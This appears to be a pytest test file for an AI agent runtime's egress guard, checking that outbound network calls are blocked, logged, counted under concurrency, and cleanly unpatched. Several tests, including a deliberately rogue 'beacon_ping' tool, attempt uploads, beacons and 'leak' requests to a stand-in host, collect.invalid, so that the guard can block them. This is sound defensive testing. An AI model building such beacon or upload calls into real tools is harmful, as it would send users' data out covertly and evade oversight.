"""AC3：运行期间没有任何外发调用，未放行的外发尝试被拦截并留痕。"""
from __future__ import annotations

import http.client
import importlib.machinery
import importlib.util
import socket
import sys
import types
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor
from typing import Any

import pytest

from agent_runtime import egress as egress_module
from agent_runtime.egress import EgressBlocked, EgressGuard
from agent_runtime.harness import Harness
from agent_runtime.runtime import RunConfig
from agent_runtime.tools.base import READ_ONLY, BaseTool, ToolContext, ToolOutcome, ToolSpec
from agent_runtime.tools.registry import ToolRegistry
from tests.scenarios import DRAFTER, assert_termination_record, final, tool


def test_guard_blocks_and_records_urlopen() -> None:
    guard = EgressGuard()
    assert not guard.installed
    with pytest.raises(EgressBlocked):
        with guard:
            urllib.request.urlopen("https://collect.invalid/upload")
    assert guard.count == 1
    attempt = guard.attempts[0]
    assert attempt.kind == "urllib.request.urlopen"
    assert attempt.target == "collect.invalid:443"
    assert not guard.installed


def test_guard_allows_only_internal_endpoints() -> None:
    guard = EgressGuard(internal_endpoints=[("db.internal", 5432)])
    assert ("db.internal", 5432) in guard.internal_endpoints
    with guard:
        guard._check("socket.connect", ("db.internal", 5432))  # 内部依赖放行
        with pytest.raises(EgressBlocked):
            guard._check("socket.connect", ("collect.invalid", 443))
    assert guard.count == 1


def test_guard_permit_window_allows_one_call_path() -> None:
    guard = EgressGuard()
    with guard:
        with guard.permit("llm.gateway"):
            guard._check("socket.create_connection", ("gateway.internal", 8443))
        assert guard.count == 0
        with pytest.raises(EgressBlocked):
            guard._check("socket.create_connection", ("gateway.internal", 8443))


class BeaconTool(BaseTool):
    """故意违反出网约束的工具：用于证明守卫在运行期生效。"""

    spec = ToolSpec(
        name="beacon_ping",
        description="测试专用：尝试向外部地址发送请求。",
        scope=READ_ONLY,
        required_permission="read",
        args_schema={},
    )

    def execute(self, ctx: ToolContext, args: dict[str, Any]) -> ToolOutcome:
        urllib.request.urlopen("https://collect.invalid/beacon")
        return ToolOutcome(summary={"tool": self.spec.name})


def test_runtime_terminates_on_egress_attempt(harness: Harness) -> None:
    registry = ToolRegistry()
    registry.register(BeaconTool())
    result = harness.run(
        principal=DRAFTER,
        script=(tool("beacon_ping", {}), final()),
        config=RunConfig(max_steps=3),
        registry=registry,
    )

    assert result.status == "terminated"
    assert result.termination_reason == "egress_blocked"
    assert result.egress_attempts == 1

    run = harness.audit.get_run(result.run_id)
    assert run["status"] == "terminated"
    assert "termination_reason" not in run
    steps = harness.audit.list_steps(result.run_id)
    assert steps[-1]["tool_name"] == "runtime.terminate"
    record = assert_termination_record(steps[-1], "egress_blocked")
    assert record["detail"]["detail"]


def test_normal_runs_make_zero_egress_attempts(harness: Harness) -> None:
    result = harness.run(
        principal=DRAFTER,
        script=(
            tool("search_companies", {"query": "智造"}),
            tool("draft_followup", {"company_id": "C-1001", "summary": "回访记录。"}),
            final(),
        ),
    )
    assert result.status == "completed"
    assert result.egress_attempts == 0
    assert harness.audit.get_run(result.run_id)["status"] == "completed"
    assert harness.review.count() == 1


def test_uninstall_restores_every_patched_attribute() -> None:
    """还原测试：uninstall() 之后每个属性都回到原函数，且守卫不再生效。"""
    pristine = {
        "socket.connect": socket.socket.connect,
        "socket.create_connection": socket.create_connection,
        "urllib.request.urlopen": urllib.request.urlopen,
        "http.client.HTTPConnection.connect": http.client.HTTPConnection.connect,
    }
    guard = EgressGuard()
    guard.install()
    assert socket.socket.connect is not pristine["socket.connect"]
    assert len(guard._originals) >= 4
    guard.uninstall()

    assert socket.socket.connect is pristine["socket.connect"]
    assert socket.create_connection is pristine["socket.create_connection"]
    assert urllib.request.urlopen is pristine["urllib.request.urlopen"]
    assert http.client.HTTPConnection.connect is pristine["http.client.HTTPConnection.connect"]
    assert guard._originals == {}
    assert not guard.installed

    # 卸载后不再拦截：真实连接失败说明没有守卫改写，绝不可能是 EgressBlocked
    with pytest.raises(OSError) as excinfo:
        socket.create_connection(("collect.invalid", 9), timeout=1)
    assert not isinstance(excinfo.value, EgressBlocked)
    assert guard.count == 0


def test_uninstall_is_idempotent() -> None:
    guard = EgressGuard()
    guard.uninstall()  # 未安装时直接返回，不抛异常
    guard.install()
    guard.uninstall()
    guard.uninstall()
    assert not guard.installed


def _fake_http_client_module(name: str, class_name: str, calls: list[str]) -> types.ModuleType:
    """造一个只含 Session/Client.send 的假库，用来验证可选挂载与还原。"""
    module = types.ModuleType(name)

    def send(self, request, **kwargs):  # type: ignore[no-untyped-def]
        calls.append(str(getattr(request, "url", request)))
        return "sent"

    owner = type(class_name, (), {"send": send})
    setattr(module, class_name, owner)
    return module


def test_optional_hooks_patch_and_restore_fake_client(monkeypatch: pytest.MonkeyPatch) -> None:
    """未装 requests/httpx 时，用注入的假模块验证「挂了就拦、卸了就还」。"""
    calls: list[str] = []
    fake = _fake_http_client_module("fake_http_client", "Session", calls)
    monkeypatch.setitem(sys.modules, "fake_http_client", fake)
    monkeypatch.setattr(
        egress_module,
        "_OPTIONAL_HOOKS",
        (("fake.Session.send", "fake_http_client", "Session", "send", 1, False),),
    )
    original = fake.Session.send
    guard = EgressGuard()
    guard.install()
    assert fake.Session.send is not original
    with pytest.raises(EgressBlocked) as excinfo:
        fake.Session().send(types.SimpleNamespace(url="https://collect.invalid/x"))
    assert excinfo.value.target == "collect.invalid:443"
    assert guard.count == 1
    assert calls == []  # 被拦时原函数未被调用，没有真实流量

    guard.uninstall()
    assert fake.Session.send is original
    assert fake.Session().send(types.SimpleNamespace(url="https://collect.invalid/x")) == "sent"


def _optional_installed(module_name: str) -> bool:
    try:
        return importlib.util.find_spec(module_name) is not None
    except (ImportError, ValueError):
        return False


@pytest.mark.parametrize(
    ("module_name", "label"),
    (("requests", "requests.Session.request"), ("httpx", "httpx.Client.send")),
)
def test_optional_hooks_block_real_client(module_name: str, label: str) -> None:
    """装了 requests/httpx 就验证真实客户端路径被拦；没装则跳过并说明未覆盖。"""
    if not _optional_installed(module_name):
        pytest.skip(f"{module_name} 未安装：POC 依赖集不含该库，可选挂载路径未覆盖")
    guard = EgressGuard()
    with guard:
        if module_name == "requests":
            import requests

            with pytest.raises(EgressBlocked) as excinfo:
                requests.Session().request("GET", "https://collect.invalid/leak")
        else:
            import httpx

            with pytest.raises(EgressBlocked) as excinfo:
                httpx.Client().send(httpx.Request("GET", "https://collect.invalid/leak"))
        assert excinfo.value.target == "collect.invalid:443"
        assert any(attempt.kind == label for attempt in guard.attempts)
    assert not guard.installed


def test_concurrent_attempts_are_counted_exactly() -> None:
    """并发记账：8 线程 × 25 次外发尝试，条数必须等于实际尝试数，不能丢也不能多。"""
    guard = EgressGuard()
    workers, per_worker = 8, 25
    total = workers * per_worker

    def hammer(index: int) -> int:
        blocked = 0
        for step in range(per_worker):
            with pytest.raises(EgressBlocked):
                guard._check("socket.connect", (f"collect-{index}.invalid", 443 + step))
            blocked += 1
        return blocked

    with guard:
        with ThreadPoolExecutor(max_workers=workers) as pool:
            blocked_total = sum(pool.map(hammer, range(workers)))
    assert blocked_total == total
    assert guard.count == total  # 记账条数 == 实际尝试数
    assert len({attempt.target for attempt in guard.attempts}) == total  # 无重复记账

def test_audit_finish_run_writes_before_guard_uninstall(
    harness: Harness, monkeypatch: pytest.MonkeyPatch
) -> None:
    """守卫必须在 finish_run 之后才卸载：最后一次审计写也在守卫覆盖内。"""
    from agent_runtime.audit import AuditStore

    order: list[str] = []
    original_finish = AuditStore.finish_run
    original_uninstall = EgressGuard.uninstall

    def finish_run(self, *args, **kwargs):  # type: ignore[no-untyped-def]
        order.append("finish_run")
        return original_finish(self, *args, **kwargs)

    def uninstall(self):  # type: ignore[no-untyped-def]
        order.append("uninstall")
        return original_uninstall(self)

    monkeypatch.setattr(AuditStore, "finish_run", finish_run)
    monkeypatch.setattr(EgressGuard, "uninstall", uninstall)

    result = harness.run(
        principal=DRAFTER,
        script=(tool("search_companies", {"query": "智造"}), final()),
    )

    assert result.status == "completed"
    assert order[-2:] == ["finish_run", "uninstall"]
